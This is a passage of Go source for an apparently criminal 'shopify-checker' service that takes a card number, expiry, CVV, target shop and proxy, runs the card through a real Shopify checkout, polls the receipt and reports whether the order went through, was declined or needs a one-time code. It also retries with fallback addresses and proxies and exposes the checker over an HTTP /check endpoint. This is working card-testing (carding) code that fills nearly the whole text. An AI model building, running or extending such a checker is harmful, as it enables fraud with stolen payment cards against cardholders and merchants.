                                                                        } else if rt3 == "SubmitFailed" {
                                                                                r3, _ := sd3["reason"].(string)
                                                                                if r3 == "" {
                                                                                        r3 = "Payment failed"
                                                                                }
                                                                                return false, r3, gateway, totalPrice, currency
                                                                        }
                                                                }
                                                        }
                                                }
                                                return false, "ORDER_TOTAL_CHANGED", gateway, totalPrice, currency
                                        }
                                        return false, "ORDER_TOTAL_CHANGED", gateway, totalPrice, currency
                                }

                                detail := locMsg
                                if detail == "" {
                                        detail = nonLocMsg
                                }
                                ccCheck := strings.ToLower(detail + " " + strings.ReplaceAll(code, "_", " "))

                                if strings.Contains(ccCheck, "missing credit card session") || strings.Contains(ccCheck, "credit card session information") {
                                        vBody2, _ := json.Marshal(vaultPayload)
                                        vReq2, err := http.NewRequest("POST", "https://checkout.pci.shopifyinc.com/sessions", bytes.NewReader(vBody2))
                                        if err == nil {
                                                for k, v := range vaultHeaders {
                                                        vReq2.Header.Set(k, v)
                                                }
                                                vResp2, err := client.Do(vReq2)
                                                if err == nil {
                                                        vBytes2, _ := io.ReadAll(vResp2.Body)
                                                        vResp2.Body.Close()
                                                        var vtd map[string]interface{}
                                                        _ = json.Unmarshal(vBytes2, &vtd)
                                                        newTok, _ := vtd["id"].(string)
                                                        if newTok != "" {
                                                                pLines := submitVariables["input"].(map[string]interface{})["payment"].(map[string]interface{})["paymentLines"].([]interface{})
                                                                if len(pLines) > 0 {
                                                                        pLines[0].(map[string]interface{})["paymentMethod"].(map[string]interface{})["directPaymentMethod"].(map[string]interface{})["sessionId"] = newTok
                                                                }
                                                                submitJSONData["variables"] = submitVariables
                                                                _, tv, _ := makeGraphQLRequest(client, &cookies, graphqlURL, params, headers, submitJSONData, 1)
                                                                tvTrimmed := strings.TrimSpace(tv)
                                                                if tvTrimmed != "" && !strings.HasPrefix(strings.ToLower(tvTrimmed), "<") {
                                                                        var jv map[string]interface{}
                                                                        if err := json.Unmarshal([]byte(tv), &jv); err == nil {
                                                                                if sdv, ok := jv["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
                                                                                        rtv, _ := sdv["__typename"].(string)
                                                                                        if rtv == "SubmitSuccess" || rtv == "SubmittedForCompletion" || rtv == "SubmitAlreadyAccepted" {
                                                                                                if rcv, ok := sdv["receipt"].(map[string]interface{}); ok {
                                                                                                        if rcv["__typename"] == "ProcessedReceipt" {
                                                                                                                return true, "ORDER_PLACED", gateway, totalPrice, currency
                                                                                                        }
                                                                                                        ridv, _ := rcv["id"].(string)
                                                                                                        if ridv != "" {
                                                                                                                time.Sleep(1 * time.Second)
                                                                                                                ppv := map[string]string{"operationName": "PollForReceipt"}
                                                                                                                pdv := map[string]interface{}{"query": queryPoll, "variables": map[string]interface{}{"receiptId": ridv, "sessionToken": sst}, "operationName": "PollForReceipt"}
                                                                                                                for pIter := 0; pIter < 4; pIter++ {
                                                                                                                        _, ptv, _ := makeGraphQLRequest(client, &cookies, graphqlURL, ppv, headers, pdv, 1)
                                                                                                                        if isCaptchaRequired(ptv) {
                                                                                                                                return true, "CARD_DECLINED", gateway, totalPrice, currency
                                                                                                                        }
                                                                                                                        var pjv map[string]interface{}
                                                                                                                        if err := json.Unmarshal([]byte(ptv), &pjv); err == nil {
                                                                                                                                if prdv, ok := pjv["data"].(map[string]interface{})["receipt"].(map[string]interface{}); ok && prdv != nil {
                                                                                                                                        ptnv, _ := prdv["__typename"].(string)
                                                                                                                                        if ptnv == "ProcessedReceipt" {
                                                                                                                                                return true, "ORDER_PLACED", gateway, totalPrice, currency
                                                                                                                                        } else if ptnv == "FailedReceipt" {
                                                                                                                                                pev, _ := prdv["processingError"].(map[string]interface{})
                                                                                                                                                petv, _ := pev["__typename"].(string)
                                                                                                                                                if petv == "PaymentFailed" {
                                                                                                                                                        pcv, _ := pev["code"].(string)
                                                                                                                                                        pmv, _ := pev["messageUntranslated"].(string)
                                                                                                                                                        if (pcv == "GENERIC_ERROR" || pcv == "PAYMENT_FAILED" || pcv == "") && pmv != "" {
                                                                                                                                                                return true, pmv, gateway, totalPrice, currency
                                                                                                                                                        }
                                                                                                                                                        if pcv != "" {
                                                                                                                                                                return true, pcv, gateway, totalPrice, currency
                                                                                                                                                        }
                                                                                                                                                        return true, "PAYMENT_FAILED", gateway, totalPrice, currency
                                                                                                                                                }
                                                                                                                                                cVal, _ := pev["code"].(string)
                                                                                                                                                if cVal == "" {
                                                                                                                                                        cVal = petv
                                                                                                                                                }
                                                                                                                                                if cVal == "" {
                                                                                                                                                        cVal = "UNKNOWN_ERROR"
                                                                                                                                                }
                                                                                                                                                return true, cVal, gateway, totalPrice, currency
                                                                                                                                        } else if ptnv == "ActionRequiredReceipt" {
                                                                                                                                                return true, "OTP_REQUIRED", gateway, totalPrice, currency
                                                                                                                                        }
                                                                                                                                        if ptnv == "ProcessingReceipt" || ptnv == "WaitingReceipt" {
                                                                                                                                                time.Sleep(1 * time.Second)
                                                                                                                                                continue
                                                                                                                                        }
                                                                                                                                }
                                                                                                                        }
                                                                                                                        if strings.Contains(ptv, "WaitingReceipt") {
                                                                                                                                time.Sleep(1 * time.Second)
                                                                                                                        } else {
                                                                                                                                break
                                                                                                                        }
                                                                                                                }
                                                                                                        }
                                                                                                }
                                                                                        } else if rtv == "SubmitRejected" {
                                                                                                if errsv, ok := sdv["errors"].([]interface{}); ok && len(errsv) > 0 {
                                                                                                        if ev, ok := errsv[0].(map[string]interface{}); ok {
                                                                                                                evCode, _ := ev["code"].(string)
                                                                                                                evDetail, _ := ev["localizedMessage"].(string)
                                                                                                                if evDetail == "" {
                                                                                                                        evDetail, _ = ev["nonLocalizedMessage"].(string)
                                                                                                                }
                                                                                                                evCheck := strings.ToLower(evDetail + " " + strings.ReplaceAll(evCode, "_", " "))
                                                                                                                if strings.Contains(evCheck, "missing credit card session") || strings.Contains(evCheck, "credit card session information") {
                                                                                                                        return false, "Card session expired, please retry", gateway, totalPrice, currency
                                                                                                                }
                                                                                                                if evDetail != "" {
                                                                                                                        return false, evDetail, gateway, totalPrice, currency
                                                                                                                }
                                                                                                                if evCode != "" {
                                                                                                                        return false, evCode, gateway, totalPrice, currency
                                                                                                                }
                                                                                                                return false, "DECLINED", gateway, totalPrice, currency
                                                                                                        }
                                                                                                }
                                                                                        } else if rtv == "SubmitFailed" {
                                                                                                rReason, _ := sdv["reason"].(string)
                                                                                                if rReason == "" {
                                                                                                        rReason = "Payment failed"
                                                                                                }
                                                                                                return false, rReason, gateway, totalPrice, currency
                                                                                        }
                                                                                }
                                                                        }
                                                                }
                                                        }
                                                }
                                        }
                                        return false, "Card session expired, please retry", gateway, totalPrice, currency
                                }

                                codeMap := map[string]string{
                                        "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE": "No delivery available (site ships locally only)",
                                        "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE":                      "No delivery available (site ships locally only)",
                                        "REQUIRED_ARTIFACTS_UNAVAILABLE":                               "Checkout requirements not met",
                                }

                                if cm, exists := codeMap[code]; exists {
                                        if code == "REQUIRED_ARTIFACTS_UNAVAILABLE" && !requiresShipping && !triedDigital {
                                                time.Sleep(1 * time.Second)
                                                _, retryText, _ := makeGraphQLRequest(client, &cookies, graphqlURL, params, headers, submitJSONData, 1)
                                                rtTrimmed := strings.TrimSpace(retryText)
                                                if rtTrimmed != "" && !strings.HasPrefix(strings.ToLower(rtTrimmed), "<") && !isCaptchaRequired(retryText) {
                                                        var rj map[string]interface{}
                                                        if err := json.Unmarshal([]byte(retryText), &rj); err == nil {
                                                                if rsd, ok := rj["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
                                                                        rtn, _ := rsd["__typename"].(string)
                                                                        if rtn == "SubmitSuccess" || rtn == "SubmittedForCompletion" || rtn == "SubmitAlreadyAccepted" {
                                                                                if rrc, ok := rsd["receipt"].(map[string]interface{}); ok {
                                                                                        if rrc["__typename"] == "ProcessedReceipt" {
                                                                                                return true, "ORDER_PLACED", gateway, totalPrice, currency
                                                                                        }
                                                                                        rrid, _ := rrc["id"].(string)
                                                                                        if rrid != "" {
                                                                                                time.Sleep(1 * time.Second)
                                                                                                rpp := map[string]string{"operationName": "PollForReceipt"}
                                                                                                rpd := map[string]interface{}{"query": queryPoll, "variables": map[string]interface{}{"receiptId": rrid, "sessionToken": sst}, "operationName": "PollForReceipt"}
                                                                                                for pIter := 0; pIter < 4; pIter++ {
                                                                                                        _, rpt, _ := makeGraphQLRequest(client, &cookies, graphqlURL, rpp, headers, rpd, 1)
                                                                                                        if isCaptchaRequired(rpt) {
                                                                                                                return true, "CARD_DECLINED", gateway, totalPrice, currency
                                                                                                        }
                                                                                                        var rpj map[string]interface{}
                                                                                                        if err := json.Unmarshal([]byte(rpt), &rpj); err == nil {
                                                                                                                if rprd, ok := rpj["data"].(map[string]interface{})["receipt"].(map[string]interface{}); ok && rprd != nil {
                                                                                                                        rptn, _ := rprd["__typename"].(string)
                                                                                                                        if rptn == "ProcessedReceipt" {
                                                                                                                                return true, "ORDER_PLACED", gateway, totalPrice, currency
                                                                                                                        } else if rptn == "FailedReceipt" {
                                                                                                                                rpe, _ := rprd["processingError"].(map[string]interface{})
                                                                                                                                rpet, _ := rpe["__typename"].(string)
                                                                                                                                if rpet == "PaymentFailed" {
                                                                                                                                        rpc, _ := rpe["code"].(string)
                                                                                                                                        rpm, _ := rpe["messageUntranslated"].(string)
                                                                                                                                        if (rpc == "GENERIC_ERROR" || rpc == "PAYMENT_FAILED" || rpc == "") && rpm != "" {
                                                                                                                                                return true, rpm, gateway, totalPrice, currency
                                                                                                                                        }
                                                                                                                                        if rpc != "" {
                                                                                                                                                return true, rpc, gateway, totalPrice, currency
                                                                                                                                        }
                                                                                                                                        return true, "PAYMENT_FAILED", gateway, totalPrice, currency
                                                                                                                                }
                                                                                                                                codeVal, _ := rpe["code"].(string)
                                                                                                                                if codeVal == "" {
                                                                                                                                        codeVal = rpet
                                                                                                                                }
                                                                                                                                if codeVal == "" {
                                                                                                                                        codeVal = "UNKNOWN_ERROR"
                                                                                                                                }
                                                                                                                                return true, codeVal, gateway, totalPrice, currency
                                                                                                                        } else if rptn == "ActionRequiredReceipt" {
                                                                                                                                return true, "OTP_REQUIRED", gateway, totalPrice, currency
                                                                                                                        }
                                                                                                                        if rptn == "ProcessingReceipt" || rptn == "WaitingReceipt" {
                                                                                                                                time.Sleep(1 * time.Second)
                                                                                                                                continue
                                                                                                                        }
                                                                                                                }
                                                                                                        }
                                                                                                        if strings.Contains(rpt, "WaitingReceipt") {
                                                                                                                time.Sleep(1 * time.Second)
                                                                                                        } else {
                                                                                                                break
                                                                                                        }
                                                                                                }
                                                                                        }
                                                                                }
                                                                        } else if rtn == "SubmitRejected" {
                                                                                if rerrs, ok := rsd["errors"].([]interface{}); ok && len(rerrs) > 0 {
                                                                                        if re, ok := rerrs[0].(map[string]interface{}); ok {
                                                                                                rcode, _ := re["code"].(string)
                                                                                                if rcode != "REQUIRED_ARTIFACTS_UNAVAILABLE" {
                                                                                                        rdetail, _ := re["localizedMessage"].(string)
                                                                                                        if rdetail == "" {
                                                                                                                rdetail, _ = re["nonLocalizedMessage"].(string)
                                                                                                        }
                                                                                                        if (rcode == "GENERIC_ERROR" || rcode == "PAYMENT_FAILED" || rcode == "") && rdetail != "" {
                                                                                                                return false, rdetail, gateway, totalPrice, currency
                                                                                                        }
                                                                                                        if rcode != "" {
                                                                                                                if val, exists := codeMap[rcode]; exists {
                                                                                                                        return false, val, gateway, totalPrice, currency
                                                                                                                }
                                                                                                                return false, rcode, gateway, totalPrice, currency
                                                                                                        }
                                                                                                }
                                                                                        }
                                                                                }
                                                                        } else if rtn == "SubmitFailed" {
                                                                                rReason, _ := rsd["reason"].(string)
                                                                                if rReason == "" {
                                                                                        rReason = "Payment failed"
                                                                                }
                                                                                return false, rReason, gateway, totalPrice, currency
                                                                        }
                                                                }
                                                        }
                                                }

                                                pi, err := fetchProducts(ourl, proxyStr, true)
                                                if err == nil && pi.VariantID != "" {
                                                        return ProcessCard(cc, mes, ano, cvv, ourl, pi.VariantID, proxyStr, true)
                                                }
                                        }

                                        fallbackCC := map[string]string{
                                                "NZ": "AU", "AU": "US", "GB": "US", "DE": "US",
                                                "FR": "US", "JP": "US", "IN": "US", "SG": "US",
                                                "HK": "US", "CN": "US", "AE": "US", "CA": "US",
                                                "SE": "US", "NO": "US", "DK": "US", "MX": "US",
                                                "CH": "US",
                                        }
                                        fbKey := fallbackCC[countryCode]
                                        if fbKey != "" {
                                                if fbEntries, ok := book[fbKey]; ok && len(fbEntries) > 0 {
                                                        fbAddr := fbEntries[rand.Intn(len(fbEntries))]
                                                        return addrFallbackSubmit(fbAddr)
                                                }
                                        }
                                        return false, cm, gateway, totalPrice, currency
                                }

                                if code == "GENERIC_ERROR" || code == "PAYMENT_FAILED" || code == "" {
                                        if detail != "" {
                                                return false, detail, gateway, totalPrice, currency
                                        }
                                        if code != "" {
                                                return false, code, gateway, totalPrice, currency
                                        }
                                        return false, "Submit Rejected", gateway, totalPrice, currency
                                }
                        }
                }
                return false, "Submit Rejected", gateway, totalPrice, currency

        } else if resultType == "Throttled" {
                return false, "Throttled", gateway, totalPrice, currency
        }

        receipt, _ := submitData["receipt"].(map[string]interface{})
        if receipt == nil {
                return false, "No receipt in submit response", gateway, totalPrice, currency
        }
        if rid == "" {
                rid, _ = receipt["id"].(string)
        }
        if rid == "" {
                return false, "No receipt ID", gateway, totalPrice, currency
        }

        pollParams := map[string]string{"operationName": "PollForReceipt"}
        pollJSONData := map[string]interface{}{
                "query":         queryPoll,
                "variables":     map[string]interface{}{"receiptId": rid, "sessionToken": sst},
                "operationName": "PollForReceipt",
        }

        time.Sleep(1 * time.Second)
        finalText := ""

        for i := 0; i < 4; i++ {
                _, finalText, _ = makeGraphQLRequest(client, &cookies, graphqlURL, pollParams, headers, pollJSONData, 1)

                if isCaptchaRequired(finalText) {
                        return true, "CARD_DECLINED", gateway, totalPrice, currency
                }

                var pollJSON map[string]interface{}
                if err := json.Unmarshal([]byte(finalText), &pollJSON); err == nil {
                        receiptData, _ := pollJSON["data"].(map[string]interface{})["receipt"].(map[string]interface{})
                        if receiptData != nil {
                                typename, _ := receiptData["__typename"].(string)
                                if typename == "ProcessedReceipt" {
                                        return true, "ORDER_PLACED", gateway, totalPrice, currency
                                } else if typename == "FailedReceipt" {
                                        errorData, _ := receiptData["processingError"].(map[string]interface{})
                                        errType, _ := errorData["__typename"].(string)
                                        if errType == "PaymentFailed" {
                                                pCode, _ := errorData["code"].(string)
                                                pMsg, _ := errorData["messageUntranslated"].(string)
                                                if (pCode == "GENERIC_ERROR" || pCode == "PAYMENT_FAILED" || pCode == "") && pMsg != "" {
                                                        return true, pMsg, gateway, totalPrice, currency
                                                }
                                                if pCode != "" {
                                                        return true, pCode, gateway, totalPrice, currency
                                                }
                                                return true, "PAYMENT_FAILED", gateway, totalPrice, currency
                                        }
                                        codeVal, _ := errorData["code"].(string)
                                        if codeVal == "" {
                                                codeVal = errType
                                        }
                                        if codeVal == "" {
                                                codeVal = "UNKNOWN_ERROR"
                                        }
                                        return true, codeVal, gateway, totalPrice, currency
                                } else if typename == "ActionRequiredReceipt" {
                                        return true, "OTP_REQUIRED", gateway, totalPrice, currency
                                }
                                if typename == "ProcessingReceipt" || typename == "WaitingReceipt" {
                                        time.Sleep(1 * time.Second)
                                        continue
                                }
                        }
                }

                if strings.Contains(finalText, "WaitingReceipt") {
                        time.Sleep(1 * time.Second)
                } else {
                        break
                }
        }

        if strings.Contains(finalText, "CAPTCHA_REQUIRED") {
                return true, "CARD_DECLINED", gateway, totalPrice, currency
        }
        if strings.Contains(finalText, "WaitingReceipt") {
                return false, "Change Proxy or Site", gateway, totalPrice, currency
        }

        var resJSON map[string]interface{}
        if err := json.Unmarshal([]byte(finalText), &resJSON); err == nil {
                if strings.Contains(finalText, "shopify_payments") {
                        return true, "ORDER_PLACED", gateway, totalPrice, currency
                }
                if pe, ok := resJSON["data"].(map[string]interface{})["receipt"].(map[string]interface{})["processingError"].(map[string]interface{}); ok {
                        if c, ok := pe["code"].(string); ok && c != "" {
                                return true, c, gateway, totalPrice, currency
                        }
                }
        }

        finalLower := strings.ToLower(finalText)
        code := extractBetween(finalText, `{"code":"`, `"`)

        if strings.Contains(finalLower, "actionreq") || strings.Contains(finalLower, "action_required") {
                return true, "OTP_REQUIRED", gateway, totalPrice, currency
        } else if strings.Contains(finalLower, "processedreceipt") {
                return true, "ORDER_PLACED", gateway, totalPrice, currency
        } else if strings.Contains(finalLower, "failedreceipt") || strings.Contains(finalLower, "declined") {
                if code != "" {
                        return true, code, gateway, totalPrice, currency
                }
                return true, "CARD_DECLINED", gateway, totalPrice, currency
        }

        return false, "Unknown Result", gateway, totalPrice, currency
}

// ProcessCardAsync runs ProcessCard in a goroutine and returns a receive-only channel.
func ProcessCardAsync(cc, mes, ano, cvv, siteURL string, variantID string, proxyStr string) <-chan Result {
        ch := make(chan Result, 1)
        go func() {
                ok, msg, gw, tp, curr := ProcessCard(cc, mes, ano, cvv, siteURL, variantID, proxyStr, false)
                ch <- Result{
                        OK:         ok,
                        Message:    msg,
                        Gateway:    gw,
                        TotalPrice: tp,
                        Currency:   curr,
                }
        }()
        return ch
}

func min(a, b int) int {
        if a < b {
                return a
        }
        return b
}

// ── HTTP Server ──────────────────────────────────────────────────────────────

type CheckRequest struct {
        CC        string `json:"cc"`
        Mes       string `json:"mes"`
        Ano       string `json:"ano"`
        CVV       string `json:"cvv"`
        Site      string `json:"site"`
        VariantID string `json:"variant_id"`
        Proxy     string `json:"proxy"`
}

type CheckResponse struct {
        OK         bool   `json:"ok"`
        Message    string `json:"message"`
        Gateway    string `json:"gateway"`
        TotalPrice string `json:"total_price"`
        Currency   string `json:"currency"`
}

func handleCheck(w http.ResponseWriter, r *http.Request) {
        if r.Method != http.MethodPost {
                http.Error(w, `{"error":"method not allowed"}`, http.StatusMethodNotAllowed)
                return
        }
        var req CheckRequest
        if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
                http.Error(w, `{"error":"invalid json"}`, http.StatusBadRequest)
                return
        }
        if req.CC == "" || req.Mes == "" || req.Ano == "" || req.CVV == "" || req.Site == "" {
                http.Error(w, `{"error":"missing required fields: cc, mes, ano, cvv, site"}`, http.StatusBadRequest)
                return
        }
        if req.VariantID == "" {
                req.VariantID = ""
        }
        ok, msg, gw, tp, curr := ProcessCard(req.CC, req.Mes, req.Ano, req.CVV, req.Site, req.VariantID, req.Proxy, false)
        resp := CheckResponse{
                OK:         ok,
                Message:    msg,
                Gateway:    gw,
                TotalPrice: tp,
                Currency:   curr,
        }
        w.Header().Set("Content-Type", "application/json")
        json.NewEncoder(w).Encode(resp)
}

func handleHealth(w http.ResponseWriter, r *http.Request) {
        w.Header().Set("Content-Type", "application/json")
        w.Write([]byte(`{"status":"ok","service":"shopify-checker"}`))
}

func main() {
        port := "3000"
        mux := http.NewServeMux()
        mux.HandleFunc("/check", handleCheck)
        mux.HandleFunc("/health", handleHealth)
        fmt.Printf("ironhawk909 checker listening on :%s\n", port)
        if err := http.ListenAndServe(":"+port, mux); err != nil {
                panic(err)
        }
}
